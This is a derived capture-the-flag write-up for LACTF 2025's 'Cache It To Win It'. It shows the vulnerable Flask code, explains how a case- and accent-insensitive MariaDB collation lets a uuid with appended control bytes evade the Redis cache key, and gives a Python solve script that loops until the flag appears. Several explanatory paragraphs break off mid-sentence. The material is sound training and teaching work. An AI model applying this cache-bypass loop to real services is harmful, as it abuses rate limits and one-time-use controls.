# Cache It To Win It

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69F2F4285F841387`
> Repository: CUCTF/ctf-writeups
> Original path: lactf-2025/web/cache-it-to-win-it/cache-it-to-win-it.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/web/cache-it-to-win-it/cache-it-to-win-it.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Lactf 2025
**Difficulty:** 

## Description

This challenge uses URL byte encodings to avoid a simple REDIS cache, allowing the attacker to execute the python code related to a path more often than intended. Artifacts: app.py: vulnerable Flask server defined in a python file docker-compose.yaml: Docker compose file to spin up the Redis cache, MariaDB SQL database, and Flask server, and set up environment variables such as the flag. Dockerfile: the Dockerfile defining the Flask server environment. init.sql: initial SQL to create the necessary tables in the database. requirements.txt: Python requirements file solve.py: Python script to solve the challenge test.py: Python scripts to test python utf-8 implementation.

## Concept

When an SQL server interprets strings, it will use a collation type, which essentially defines how it decides if two strings are equal, and how to sort them if not. There are normally rules related to how it handles capital letters, whitespace, both generally and trailing, and the full utf character set with accents and the like. By default, this mariaDB database uses the utf8mb4_uca1400_ai_ci collation. This collation is case insensitive (ci) and accent insensitive (ai). The normalize_uuid function does capitalize every letter before saving in the cache, so we will not be able to just capitalize a letter to solve this, but it has no way to deal with accents. By default, python will both dea

## Objective

Reproduce the documented solution for Cache It To Win It and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Context
- Vulnerability
- Exploitation
- Exploitation (command 2)

## Tools

python, strings, file, docker

## Phases

### analysis: Context

The Cache It To Win It challenge authors provide a website that serves as the challenge. They also provide a copy of the server source code, in the form of a Python file (app.py). The server is a simple Flask server, which contains backend logic and serves the user a barebones frontend. The site has very little user input, just assigning the user a unique user ID, then allowing them to check if they "won." When the user clicks the link to check if they are a winner, they are directed to this pag

```python
def normalize_uuid(uuid: str):
    uuid_l = list(uuid)
    i = 0
    for i in range(len(uuid)):
        uuid_l[i] = uuid_l[i].upper()
        if uuid_l[i] == "-":
            uuid_l.pop(i)
            uuid_l.append(" ")

    return "".join(uuid_l)

def make_cache_key():
    return f"GET_check_uuids:{normalize_uuid(request.args.get('uuid'))}"[:64]  # prevent spammers from filling redis cache

check_bp = Blueprint("check_bp", __name__)

@check_bp.route("/check")
@cache.cached(timeout=604800, make_cache_key=make_cache_key)
def check():
    user_uuid = request.args.get("uuid")
    if not user_uuid:
        return {"error": "UUID parameter is required"}, 400

    run_query("UPDATE users SET value = value + 1 WHERE id = %s;", (user_uuid,))
    res = run_query("SELECT * FROM users WHERE id = %s;", (user_uuid,))
    g.cache_hit = False
    if "affected_rows" not in res:
        print("ERRROR:", res)
        return "Error"
    if res["affected_rows"] == 0:
        return "Invalid account ID"
    num_wins = res["result"][0]["value"]
    if num_wins >= 100:
        return f"""CONGRATS! YOU HAVE WON.............. A FLAG! {os.getenv("FLAG")}"""
    return f"""Congrats! You have won! Only {100 - res["result"][0]["value"]} more wins to go.
    Next attempt allowed at: {(datetime.datetime.now() + datetime.timedelta(days=7)).isoformat(sep=" ")} UTCGo back to the homepage"""
```

**Expected:** Returning via the link and and checking again if you won does not decrement the counter, instead you get a cache hit in the response headers.

### analysis: Vulnerability

When an SQL server interprets strings, it will use a collation type, which essentially defines how it decides if two strings are equal, and how to sort them if not. There are normally rules related to how it handles capital letters, whitespace, both generally and trailing, and the full utf character set with accents and the like. By default, this mariaDB database uses the utf8mb4_uca1400_ai_ci collation. This collation is case insensitive (ci) and accent insensitive (ai). The normalize_uuid func

Documented artifact:
b'Caf\xc3\xa9' normalized is b'CAF\xc3\x89'
b'cafe\xcc\x81' normalized is b'CAFE\xcc\x81'
b'cafe\x01' normalized is b'CAFE\x01'
b'cafe\x00' normalized is b'CAFE\x00'

### exploitation: Exploitation

Exploit overview: The exploit uses the fact that the collation can map several different strings to the same value for purposes of the SQL database. Input restrictions: We are sending strings over the web, so we have to url-encode them. Additionally, the make_cache_key function limits the length of the string to 64 bytes, so any changes beyond 64 bytes will not be seen by the cache. Exploit Description: Dealing with which ascii chars make valid accents is a bit of a pain, and there is little in

Documented artifact:
https://cache-it-to-win-it.chall.lac.tf/check?uuid=a23d3e4b-bde2-4211-bf53-df0ddc42d301%01

Congrats! You have won! Only 98 more wins to go.

### exploitation: Exploitation (command 2)

Exploit overview: The exploit uses the fact that the collation can map several different strings to the same value for purposes of the SQL database. Input restrictions: We are sending strings over the web, so we have to url-encode them. Additionally, the make_cache_key function limits the length of the string to 64 bytes, so any changes beyond 64 bytes will not be seen by the cache. Exploit Description: Dealing with which ascii chars make valid accents is a bit of a pain, and there is little in

```python
import requests
from bs4 import BeautifulSoup
server = "https://cache-it-to-win-it.chall.lac.tf/"
response = requests.get(server)
soup = BeautifulSoup(response.text, 'html.parser')
# getting the uuid string
uuid_str = soup.title.string
response = requests.get(server + "check?uuid=" + uuid_str)
add = ""
counter = 0
print("uuid:", uuid_str)
#iterating through nonprintable chars. We have to use 2 so the total gets to 100.
while "FLAG" not in response.text:
    add = "%" + hex(counter % 31)[2:].zfill(2) + "%" + hex(counter // 31)[2:].zfill(2)
    response = requests.get(server + "check?uuid=" + uuid_str + add)
    counter += 1
print(response.text)
```

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `lactf-2025/web/cache-it-to-win-it/cache-it-to-win-it.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/lactf-2025/web/cache-it-to-win-it/cache-it-to-win-it.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
